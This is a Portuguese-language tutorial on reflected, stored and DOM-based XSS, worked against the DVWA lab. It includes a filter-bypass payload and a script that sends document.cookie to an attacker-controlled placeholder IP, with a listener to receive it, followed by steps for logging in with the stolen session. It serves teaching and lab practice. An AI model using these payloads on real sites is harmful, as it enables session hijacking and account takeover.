# Cross-Site Scripting (XSS)

Injeção de código HTML/JavaScript malicioso em uma aplicação web vulnerável. É uma falha **client-side**, ou seja, o código malicioso executa no navegador de quem visita a página, existe 3 métodos de XSS, refletido, Armazenado e DOM-based.
## Nessa documentação deixarei um tutorial de como é feito os ataques, utilizarei o metasploitable para testar essa vuln.
>Apenas para fins didáticos!
# Menu de navegação
- [Tutorial do XSS Refletido](#tutorial-do-xss-refletido)
- [Tutorial do XSS Stored (Permanente)](#tutorial-do-xss-stored-permanente)
- [Sobre o XSS Dom](#DOM-based-XSS)
- [Onde as falhas ocorrem](#onde-as-falhas-ocorrem)
- [Riscos de um XSS](#riscos-de-um-xss)
- [Como automatizar pelo ZAP](#automatizar-pelo-ZAP)

## Material de apoio
[Site detalhado aqui](https://portswigger.net/web-security/cross-site-scripting/reflected)

[Pagina com payload](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)

[Download do PDF de payload](payloads/xss-cheatsheet.pdf)

---

## Onde as falhas ocorrem

A causa raiz é sempre a mesma: **falta de sanitização dos dados**, quando a aplicação pega algo digitado pelo usuário (campo de busca, comentário, URL) e exibe de volta na página sem filtrar ou escapar caracteres especiais como `<` , `>` , `/` etc...

Referência: [owasp.org](https://owasp.org), tem uma tabela de classificação de risco (severidade) pra esse e outros tipos de vulnerabilidade.

## Riscos de um XSS
- Roubo de sessão (sequestrar o cookie de login de outro usuário)
- Captura de teclas digitadas (keylogging)
- Redirecionamento para sites falsos (phishing)
- Desfiguração da página (defacement)

---

## Refletido

O ataque não fica salvo em lugar nenhum, ele só "reflete" de volta na resposta da página, então você precisa convencer a vítima a clicar em um link malicioso específico (ex: um parâmetro de busca manipulado na URL).

## Tutorial do XSS Refletido

**Nível Low**, sem nenhuma proteção, o código é escrito direto na página:
Primeiro iremos ver o comportamento do site digitando no input
```html
my name is syler
```
![image](images/xss-1.png)

escrevemos normalmente

![image](images/xss-2.png)

na pagina principal retornou a mensagem ```hello e texto digitado```

Agora vamos pro teste de XSS, vamos ver se o site aceita caracteres especiais `<`, `/`

![image](images/xss-3.png)

não retornou os caracteres, porém ao visualizar o código fonte da página podemos ver que houve uma injeção de código no arquivo

![image](images/xss-4.png)

Se rodarmos um código malicioso em JavaScript podemos disparar alguma requisição. vamos disparar um alert 
```<script>alert('Xss refletido passou')</script>```

![image](images/xss-5s.png)

podemos ver que funcionou!

agora vamos fazer um roubo de sessão
# Qual é o perigo de um roubo de sessão?
iremos usar a mesma sessão de um client, agora imagina em um cenário onde a sessão é de um admin, teríamos acesso a uma área restrita

primeiro iremos criar um server pra receber o cookie de sessão

```sudo python3 -m http.server 80```

![image](images/xss-6s.png)

agora rodamos o código no input e submetemos
```<script>new Image().src='http://SEU-IP/?='+document.cookie</script>```

![image](images/xss-7.png)

Agora que temos a sessão é só logar

# Como logar com a sessão roubada?
Entre na tela de login pelo navegador (como nesse teste estamos roubando uma sessão nossa, precisamos entrar em outro navegador que não tenha o cookie de sessão atual)
![image](images/xss-8.png)

Colocamos a chave de sessão roubada e removemos o `login.html` da url, dessa forma cairemos direto na tela administrativa
![image](images/xss-9.png)
![image](images/xss-10.png)


> ⚠️ Isso só deve ser testado em ambientes próprios e isolados (DVWA, labs locais). Fazer isso contra sites reais sem autorização é crime.

## Tutorial do XSS Stored (Permanente)

### O que é

Diferente do Refletido, aqui o payload não some depois de uma única requisição, ele é **salvo pelo servidor** (geralmente num banco de dados) e passa a ser **entregue de volta pra qualquer pessoa** que acessar aquele conteúdo depois, sem precisar de um link malicioso específico.

Isso acontece em qualquer funcionalidade onde a aplicação recebe um dado do usuário e **guarda** esse dado pra exibir depois, o exemplo clássico é uma seção de **comentários**: se o campo não sanitiza o que foi digitado, o comentário malicioso fica salvo no banco e é renderizado toda vez que a página é carregada por qualquer visitante.

### Por que é mais perigoso que o Refletido

- **Não depende de engenharia social**: no Refletido, você precisa convencer a vítima a clicar num link específico. No Stored, o ataque já está ali, esperando qualquer um acessar a página normalmente.
- **Atinge múltiplos usuários automaticamente**: o mesmo payload salvo é disparado pra todo mundo que visualizar aquele conteúdo, sem esforço adicional do atacante.
- **Não é barrado por filtros de XSS do navegador**: como o payload chega como parte legítima da resposta do servidor (não como parâmetro suspeito na URL), ele passa despercebido por proteções que normalmente detectam XSS refletido.

### Onde costuma aparecer

Qualquer funcionalidade que processa e guarda entrada do usuário para reexibir depois:
- Comentários e avaliações
- Mensagens de fórum/chat
- Campos de perfil (nome, bio, assinatura)
- Até canais indiretos, como e-mails processados por um sistema de webmail

---

![image](images/xss-stored.png)

# Agora vamos para a parte prática
> Usaremos o modo médio de segurança
## Análise e comportamento

Primeiro iremos entender como a máquina responde escrevendo algo simples

![image](images/xss-stored-img1.png)

Note que ao submeter o texto iremos ter a mensagem de forma constante mesmo atualizando a página, é o mesmo comportamento de redes sociais.
Nossa mensagem foi processada pelo sistema e enviada para o banco de dados, distribuindo para todos os usuários que acessarem o site.
Agora iremos para o primeiro teste, colocando um código simples

```<script>alert('1')</script>```

![image](images/xss-stored-img2.png)

O sistema impediu o uso de caracteres `<` e `>`.
Como o DVWA é um ambiente didático, ele oferece a opção de ver o código do backend, no canto inferior direito `View source`.
> Em um ambiente real essa opção não existe!

![image](images/xss-stored-img3.png)

Ao analisar o código, podemos perceber que no input de comentários `message input` tem um sanitizador que remove o uso de html `$message = htmlspecialchars(message);`. Mas note que essa mesma sanitização não ocorre no campo de nome `name input`. Vamos fazer o teste lá.

![image](images/xss-stored-img4.png)

Existe um ponto interessante aqui: o input name permite apenas 10 caracteres. Em um sistema é importante validar isso no backend, caso não esteja, possibilita a manipulação pelo html, e isso é uma falha do servidor.

![image](images/xss-stored-img5.png)

Alteramos via painel de desenvolvedor para 50 caracteres e rodaremos o código

```<ScriPt>alert('1')<ScriPt>```

Dessa forma o código vai passar

![image](images/xss-stored-img6.png)

Toda vez que voltarmos para a página ela irá rodar o script, dessa forma conseguimos ver a vuln.

> Notas: para evitar essa vuln, precisaria adicionar o bloqueio de html `message = htmlspecialchars(message);`

## DOM based XSS

### O que é

É o tipo mais avançado dos três. Diferente do Refletido e do Stored, o DOM-based acontece **inteiramente dentro do navegador**, o payload malicioso nunca precisa passar pelo servidor. A vulnerabilidade mora no próprio código JavaScript da página, na forma como ele manipula o **DOM** (a estrutura de elementos HTML que o navegador monta pra renderizar a página).

Por isso, esse tipo pode escapar de filtros tradicionais do lado do servidor (como o `htmlspecialchars()` que vimos no Stored), já que o servidor nunca chega a ver o payload completo.

### Os dois conceitos-chave: Source e Sink

Pra entender DOM XSS, precisa entender esses dois termos:

- **Source (origem):** é de onde o dado controlável pelo atacante vem. Normalmente é algo que o usuário pode manipular direto pela URL ou pelo navegador.

  Exemplos comuns de source:
  - `location.search` (parâmetros da URL)
  - `location.hash` (parte depois do `#` na URL)
  - `document.cookie`
  - `document.referrer`

- **Sink (destino/ralo):** é a função JavaScript "perigosa" pra onde esse dado é enviado. Se o dado do source cai num sink sem passar por nenhuma validação, o código do atacante é executado.

  Exemplos comuns de sink:
  - `document.write()`
  - `innerHTML`
  - `eval()`

### Como a falha acontece, na prática

1. O site lê algum dado controlável (ex: `location.search`, ou seja, o que vem depois do `?` na URL)
2. Esse dado é passado direto pra um sink perigoso (ex: `document.write()` ou `innerHTML`), sem nenhum tratamento
3. Se o atacante colocar um payload no lugar certo da URL, o navegador da vítima executa esse código ao carregar a página

### Exemplo simplificado

```js
// código vulnerável
document.write("Resultado da busca: " + location.search);
```

Se a URL for manipulada assim:
```
https://site.com/busca?x=<script>alert(document.cookie)</script>
```

O `document.write()` escreve esse valor direto na página, executando o script.

### Por que é mais difícil de detectar

- O payload pode nunca aparecer no código-fonte retornado pelo servidor (view-source), já que a manipulação acontece depois, no navegador
- Ferramentas de varredura tradicionais do lado do servidor não enxergam esse tipo de fluxo
- Pra encontrar, geralmente se usa ferramentas específicas (como o **DOM Invader**, do próprio Burp Suite) que rastreiam o caminho entre sources e sinks dentro do JavaScript da página

> ⚠️ Testar isso só em ambientes próprios e autorizados (DVWA, labs do próprio PortSwigger, etc).
